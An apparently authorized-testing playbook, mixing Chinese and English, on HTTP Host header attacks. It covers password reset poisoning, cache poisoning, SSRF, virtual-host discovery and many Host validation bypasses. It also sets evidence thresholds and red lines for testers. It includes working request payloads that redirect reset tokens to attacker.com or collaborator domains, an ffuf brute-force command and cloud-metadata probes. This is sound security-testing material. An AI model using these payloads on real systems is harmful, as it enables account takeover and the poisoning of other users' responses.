> 短表「Host 毒重置信」在 §2 下，用标题搜即可。有重置/激活口就打 Host / XFH（`dig-scope` §4.2.2），不必先看见邮件长什么样。没这类口，不要拿随机页空改 Host 来勾表。  
> 新增 §0 证据门、§2.1 重置绑定、§3.1 缓存安全证明、§5.1 vhost 小样本、§6.8 更多变体/H2、§7.1 框架/网关、§10.1 证据/红线；来自 class01/02 与实战整理。

# http-host-header

# HTTP Host Header Attacks — Injection & Routing Abuse

## 0. 先判：Host 反射 ≠ 洞 / 证据门

| 现象 | 算成 | 不算 |
|---|---|---|
| Host 出现在响应/链接 | 只是反射 | 单独不报 |
| 重置/激活邮件链接到控制域 + token 可用 | 密码重置毒化 → 账号接管 | 只反射 Host/邮件仍原站/token 绑死 |
| 缓存响应含控制域 + 其他请求命中 | 缓存投毒 | 只自己命中/缓存键含 Host |
| Host 路由到内网/admin vhost + 读到内容 | SSRF/虚拟主机越权 | 只不同页面/默认页 |
| Host 拼 Location 到外域 | 开放重定向 | 只反射 |
| Host 拼 script/link 并执行 | XSS | CSP 拦/只文本 |
| 只 400/403/同页 | 无 | — |

**红线：** 重置只用**自己的测试账号/邮箱**，不向真实受害者发信；缓存投毒只打**唯一测试 path**，打完清缓存/回滚；vhost 只小样本，不爆破；元数据/内网只证明可达，不拿凭据横向。  
**Host 反射不是洞：** 必须落到 token/缓存/admin/SSRF/XSS 的最终状态；落不落只认 `vuln-report-format`。

## 1. ATTACK SURFACE

The Host header is used by web applications and infrastructure for:

| Usage | Exploitation |
|---|---|
| URL generation (password reset links, email links) | Inject attacker domain → user clicks link to attacker |
| Virtual host routing | Spoof Host → access internal/admin vhost |
| Cache key component | Inject different Host → poison cache for all users |
| Reverse proxy routing | Host determines backend → SSRF to internal services |
| Access control decisions | Host-based ACLs can be bypassed |
| Canonical URL / SEO redirects | Host injection → open redirect |

---

## 2. PASSWORD RESET POISONING

### Host 毒重置信（短表有指针）

认：清单有重置 / 激活 / 邀请发信口（`dig-scope` §4.2.2）。不必先看见邮件里是不是用 Host 拼的。

打：

1. 对自己的号走一遍重置，看信里链接用的是不是请求里的 Host。
2. 再打一次，把 `Host` 改成协作域名。被 400/403 拦了，**Host 保持原站**，只加 `X-Forwarded-Host: 协作域`（很多框架只验 Host、拼链却吃 XFH）。
3. 还可试 `Host: 原站.协作域`、`Host: 原站:@协作域`、请求行绝对 URI。

算成：协作域收到带 token 的重置/激活链，拿到 token 能在**原站**换别人的密。只反射 Host、邮件不跟 → 没成。

假点：信里仍是原站；token 绑死本机会话点不开；只改了展示域名、点开还要原站验证码。单站没中不删短表这行。有重置口仍打 Host/XFH，不必先看到信。没这类口才不用拿随机页改 Host。

OAuth 变体：未登录授权地址口（`GetAuthorizationUrl` 一类）回包用 Host 拼 `redirect_uri`。改 Host 后打开官方身份页，仍 200 且 URL 里回调是外域 → 算成（登完码落到外域）。身份页拒外域 → 假点。XFH 本站无效也试。


The most common and impactful Host header attack.

### How It Works

```
1. Attacker requests password reset for victim@target.com
2. Attacker modifies Host header in the reset request:
   POST /forgot-password HTTP/1.1
   Host: attacker.com    ← injected
   
   email=victim@target.com

3. Server generates reset link using Host header value:
   "Click here to reset: https://attacker.com/reset?token=SECRET_TOKEN"

4. Victim receives email, clicks link → token sent to attacker
5. Attacker uses token on real target.com to reset password
```

### Testing

```http
POST /forgot-password HTTP/1.1
Host: attacker-collaborator.burpcollaborator.net
Content-Type: application/x-www-form-urlencoded

email=victim@target.com
```

Check Burp Collaborator for incoming HTTP request with the reset token.

### Variants

- Some apps concatenate: `Host: target.com.attacker.com` → link becomes `https://target.com.attacker.com/reset?token=xxx`
- Some apps use only the port portion: `Host: target.com:@attacker.com` → parsed as `attacker.com` in some URL parsers

### 2.1 密码重置：现代绑定与证明边界

- **Host 来源：** `Host`、`X-Forwarded-Host`、`Forwarded: host=`、`X-Forwarded-Server`、配置 base URL；先确定链接用哪个拼。  
- **Token 绑定：** 可能绑 session/IP/UA/一次性/过期；拿到 token 不代表能在攻击者浏览器换密。用**自己的账号/邮箱**在同一浏览器/会话验证，不碰真实用户。  
- **测试：** 自己的号发重置 → 收信 → 看链接 host → 改 Host/XFH 再发 → 收到控制域链接 → 在原站用 token 改**自己的**密；只证明自己的账号。  
- **OAuth 变体：** 未登录授权地址口用 Host 拼 `redirect_uri`；改 Host 后身份页仍 200 且回调外域 → 算成；身份页拒外域 → 假点（见 §0）。  
- **假点：** 邮件固定 base URL；Host 校验；token 绑 session/IP；邮件没发/进垃圾；只改展示域名。  
- **红线：** 只用自己的邮箱/账号；不向真实受害者发重置；不改别人密。

---

## 3. WEB CACHE POISONING VIA HOST

```
1. Attacker sends:
   GET / HTTP/1.1
   Host: attacker.com

2. If cache keys on URL path but NOT on Host header:
   → Response cached with attacker.com in generated links/content

3. Subsequent users requesting GET / receive the poisoned response
   → Links point to attacker.com, scripts load from attacker.com
```

**Key requirement**: Cache must not include Host header in cache key, but application must use Host in response body.

Test by sending two requests with different Host values and checking if the second request returns the first's Host in the response.

### 3.1 缓存投毒：安全证明

- **缓存键：** 多数 CDN 含 Host；重点试 `X-Forwarded-Host`/`X-Host` 是否未进 key；看 `Vary`、`X-Cache`、`Age`。  
- **测试：** 选**唯一测试 path**（带随机 marker），两次 Host/XFH 对照；看响应体、`X-Cache: HIT/MISS`；再不带攻击 Host 请求同一 path，是否命中污染内容。  
- **算成：** 其他请求命中你写入的内容/链接；只自己命中/缓存键含 Host → 不算。  
- **假点：** CDN 把 Host 纳入 key；`Vary: Host`；per-user cache；只 MISS。  
- **红线：** 只打唯一测试 path，不投首页/共享资源；打完 purge/等过期；不影响真实用户。

---

## 4. SSRF VIA HOST ROUTING

When a reverse proxy uses Host header to route to backends:

```
GET /api/internal HTTP/1.1
Host: internal-admin-panel.local

→ Reverse proxy routes request to internal-admin-panel.local
→ Attacker accesses internal service
```

Common in:
- Nginx `proxy_pass` based on `$host`
- Apache `ProxyPass` with virtual host routing
- Kubernetes Ingress controllers
- Cloud load balancers

---

## 5. VIRTUAL HOST BYPASS

Many servers host multiple applications on the same IP via virtual hosting:

```
Target:  Host: www.target.com  → public site
Hidden:  Host: admin.target.com → admin panel (not in public DNS)
Hidden:  Host: staging.target.com → staging environment
Hidden:  Host: localhost → server status page
```

### Discovery

```
1. Brute-force Host header with common vhost names:
   ffuf -u http://TARGET_IP -H "Host: FUZZ.target.com" -w vhosts.txt

2. Try special values:
   Host: localhost
   Host: 127.0.0.1
   Host: admin
   Host: internal
   Host: intranet

3. Compare response size/content to identify different vhosts
```

### 5.1 vhost 发现：小样本，不爆破

- **来源：** 证书 SAN、DNS 历史、JS/FOFA、错误页、默认 vhost；Host 试 `localhost`/`127.0.0.1`/`admin`/`internal`/`staging`/`intranet`/`169.254.169.254`。  
- 只 10-20 个高价值候选，不跑大字典；比较状态/长度/标题/关键内容。  
- **算成：** 读到 admin/internal 内容或不同应用；只不同标题/默认页 → 不算。  
- **假点：** 同一 SPA、WAF 块页、DNS 泛解析。  
- **红线：** 只访问，不爆破、不压测；不拿内网凭据横向。

---

## 6. BYPASS TECHNIQUES WHEN HOST IS VALIDATED

### 6.1 Override Headers

Many frameworks/proxies trust these headers over the Host header:

| Header | Frameworks That Trust It |
|---|---|
| `X-Forwarded-Host` | Symfony, Laravel, Django (when `USE_X_FORWARDED_HOST=True`), Rails (behind proxy) |
| `X-Host` | Some custom proxy configurations |
| `X-Original-URL` | IIS with URL Rewrite module |
| `X-Rewrite-URL` | IIS with URL Rewrite module |
| `Forwarded: host=attacker.com` | RFC 7239 compliant proxies |
| `X-Forwarded-Server` | Apache mod_proxy |

Test all simultaneously:

```http
GET /forgot-password HTTP/1.1
Host: target.com
X-Forwarded-Host: attacker.com
X-Host: attacker.com
X-Original-URL: /forgot-password
Forwarded: host=attacker.com
```

### 6.2 Absolute URL in Request Line

```http
GET http://attacker.com/path HTTP/1.1
Host: target.com
```

Per HTTP/1.1 spec (RFC 7230): if the request line contains an absolute URI, the Host header SHOULD be ignored. Some servers follow this, some don't — the mismatch between proxy and backend creates the vulnerability.

### 6.3 Double Host Header

```http
GET /path HTTP/1.1
Host: target.com
Host: attacker.com
```

Behavior varies:
- Some proxies validate first Host, app uses second
- Some servers concatenate: `target.com, attacker.com`
- RFC says: if both differ, return 400. Most servers don't.

### 6.4 Host with Port / Credentials

```http
Host: target.com:@attacker.com
Host: target.com:evil.com
Host: target.com#@attacker.com
Host: attacker.com%23@target.com
```

URL parsers may extract the "host" portion differently when credentials (`@`) or fragments (`#`) are present.

### 6.5 Trailing Dot

```http
Host: target.com.
```

DNS treats `target.com.` and `target.com` identically (trailing dot = FQDN). But Host validation may not strip the trailing dot → `target.com. ≠ target.com` in string comparison → bypass whitelist.

### 6.6 Tab / Space Injection

```http
Host: target.com\tattacker.com
Host: target.com attacker.com
```

Some parsers split on whitespace; the server may use `attacker.com` portion while validation checks `target.com` portion.

### 6.7 Wrap-Around / Enclosed Values

```http
Host: "attacker.com"
Host: <attacker.com>
```

Quoted or bracketed values may be stripped by the app but not by the validator.

### 6.8 更多 Host 变体 / H2 :authority

| 变体 | 目的 |
|---|---|
| `Host: target.com.` / `TARGET.COM` | 尾点/大小写绕过字符串比较 |
| `Host: target.com:80` / `:443@evil.com` | 端口/userinfo 解析差 |
| `Host: target.com%00.evil.com` | 截断/编码差 |
| `Host: target.com%2f@evil.com` | 编码 `/` 当 userinfo |
| `Host: evil.com#target.com` / `?target.com` | fragment/query 混淆 |
| `Host: target。com` / `target．com` | Unicode 点规范化 |
| `Host: target.com, evil.com` | 逗号多值，前后端取不同 |
| `Host: target.com` + 第二个 `Host: evil.com` | 双 Host，代理/应用取不同 |
| `Host: target.com` + obs-fold 续行 | 折行解析差 |
| `X-Forwarded-Host: target.com, evil.com` | 多值取首/取末 |
| `Forwarded: host=target.com;host=evil.com` | RFC 7239 链式 |
| `X-Original-Host` / `X-HTTP-Host-Override` / `X-Forwarded-Server` | 框架/代理信任的替代头 |
| H2 `:authority: evil.com` + `Host: target.com` | H2/H1 降级解析差 |

> 一次只改一个；重置链接用真实浏览器验证。H2 `:authority` 与 `Host` 不一致时，代理/WAF/应用可能各取一个。

---

## 7. FRAMEWORK-SPECIFIC BEHAVIOR

| Framework | Host Source | Gotcha |
|---|---|---|
| **PHP** | `$_SERVER['HTTP_HOST']` (raw header, directly injectable) | `SERVER_NAME` is safer only with `UseCanonicalName On` |
| **Django** | `HttpRequest.get_host()` checks X-Forwarded-Host first (if enabled) | `USE_X_FORWARDED_HOST=True` bypasses `ALLOWED_HOSTS` |
| **Rails** | `request.host` from Host header; trusts `X-Forwarded-Host` behind proxy | Rails 6+ `HostAuthorization` middleware mitigates |
| **Node/Express** | `req.hostname` / `req.headers.host`; with `trust proxy` uses X-Forwarded-Host | No built-in host validation |

### 7.1 更多框架 / 网关

| 栈 | Host 来源/坑 |
|---|---|
| ASP.NET Core | `Request.Host`、`AllowedHosts`、`UseForwardedHeaders`；代理头可能覆盖 |
| Java/Spring | `ForwardedHeaderFilter`、`server.forward-headers-strategy`；`X-Forwarded-Host` |
| Nginx | `$host` vs `$http_host`；`proxy_set_header Host $host` 会改写 |
| Envoy | `:authority` / `x-forwarded-host`；路由按 authority |
| Traefik | `Host` 规则；`X-Forwarded-Host` |
| K8s Ingress | `host` 规则；默认 backend |
| FastAPI/Starlette | `TrustedHostMiddleware`；`root_path` |
| Gin | `TrustedProxies`；`X-Forwarded-Host` |
| Express | `trust proxy` 后信 XFH |
| 云 LB/API Gateway | 默认域名/自定义域；Host 路由 |

> 核心坑：代理验一个头、应用用另一个头；或代理改写 `Host` 但保留 XFH。一次只改一个头。

---

## 8. CONNECTION-STATE ATTACKS

A sophisticated variant exploiting HTTP keep-alive:

```
Connection 1:
  Request 1: GET / HTTP/1.1    ← Valid Host: target.com
              Host: target.com     → Proxy validates, forwards, keeps connection open

  Request 2: GET /admin HTTP/1.1  ← Evil Host on SAME connection
              Host: evil.com       → Some proxies skip validation on subsequent requests
                                     (they validated the connection on first request)
```

This works against proxies that perform Host validation only on the first request of a keep-alive connection.

### Testing

```
1. Use Burp Repeater with "Connection: keep-alive"
2. Send normal request first
3. On same connection, send request with manipulated Host
4. Check if second request is processed differently
```

---

## 9. HOST HEADER ATTACK DECISION TREE

```
Application uses Host header in responses/behavior?
│
├── Test direct Host injection
│   ├── Change Host to attacker domain → reflected in response?
│   │   ├── YES → Check impact:
│   │   │   ├── In password reset emails? → PASSWORD RESET POISONING
│   │   │   ├── In cached responses? → WEB CACHE POISONING
│   │   │   ├── In redirects? → OPEN REDIRECT
│   │   │   └── In script/link URLs? → XSS VIA HOST
│   │   └── NO (400/403/different response) → Host is validated
│   │
│   └── Host validated? Try bypasses:
│       ├── X-Forwarded-Host header
│       ├── X-Host / X-Original-URL / Forwarded header
│       ├── Absolute URL in request line
│       ├── Double Host header
│       ├── Host: target.com:@attacker.com (URL parser confusion)
│       ├── Host: target.com. (trailing dot)
│       ├── Tab/space injection in Host value
│       └── Connection-state attack (valid first request, evil second)
│
├── Test virtual host enumeration
│   ├── Brute-force Host values against target IP
│   ├── Try: localhost, admin, staging, internal, intranet
│   └── Compare response sizes for different Host values
│
├── Test SSRF via Host routing
│   ├── Host: 127.0.0.1 → internal service?
│   ├── Host: internal-hostname.local → internal routing?
│   └── Host: 169.254.169.254 → cloud metadata?
│
└── No Host-based behavior found
    └── Check if app uses Host in server-side operations
        (email generation, webhook URLs, API callbacks)
```

---

## 10. TRICK NOTES — WHAT AI MODELS MISS

1. **Password reset poisoning doesn't require the victim to be logged in** — you request the reset, the victim just clicks the link. The token lands on your server.
2. **X-Forwarded-Host is the #1 missed bypass**: Most Host validation checks `Host` header but frameworks silently prefer `X-Forwarded-Host` when behind a proxy.
3. **Double Host header is protocol-valid but behavior-undefined**: RFC says reject with 400, but almost no server actually does this. The mismatch between proxy and app is the vulnerability.
4. **Absolute URI overrides Host per RFC**: `GET http://evil.com/path HTTP/1.1\nHost: target.com` — the spec says use the request-line URI. But not all implementations agree.
5. **Cache poisoning via Host requires the cache to exclude Host from the key**: Most CDNs include Host in the cache key. But custom Varnish/Nginx caches may not. Also test with `X-Forwarded-Host` as cache key differentiator.
6. **Connection-state attacks are rarely tested**: Automated scanners don't test keep-alive behavior. Manual testing via Burp Repeater's connection reuse is essential.
7. **DNS rebinding + Host attacks**: If you control DNS, point your domain to the target's IP → your domain resolves to their server → Host header says your domain, but request hits their server. Useful for bypassing IP-based access controls.

### 10.1 证据 / 假点 / 红线

| 算成 | 不算 |
|---|---|
| 重置邮件带 token 到控制域，原站能改**自己**密 | 只反射 Host；邮件仍原站；token 绑死 |
| 缓存其他请求命中污染内容 | 只自己命中；缓存键含 Host/`Vary` |
| 读到 admin/internal 内容 | 只不同标题/默认页 |
| Host 路由到内网/元数据并回显 | 只 403/连接失败 |
| Location 外域且浏览器真跳 | 只反射 |
| script/link 真执行 | CSP 拦/只文本 |

**红线：** 重置只用自己账号/邮箱；不向真实受害者发信；缓存只打唯一测试 path 并 purge；vhost 只小样本；元数据/内网只证明可达，不拿凭据横向；不爆破/不压测。  
**报告：** 只认 `vuln-report-format`；Host 反射单出不算；写清 token/缓存/vhost/SSRF 的最终证据，不把“Host 可控”写成账号接管。

## 11. 相关模块

- 开放重定向：`open-redirect-test.md`
- 认证/重置：`authbypass-test.md`
- 缓存：`cache-poisoning-test.md`
- SSRF：`ssrf-test.md`
- XSS：`xss-test.md`
- 网关/路由：`api-gateway-test.md`
- DNS rebinding：`dns-rebinding-test.md`
- OAuth：`oauth-jwt-test.md`
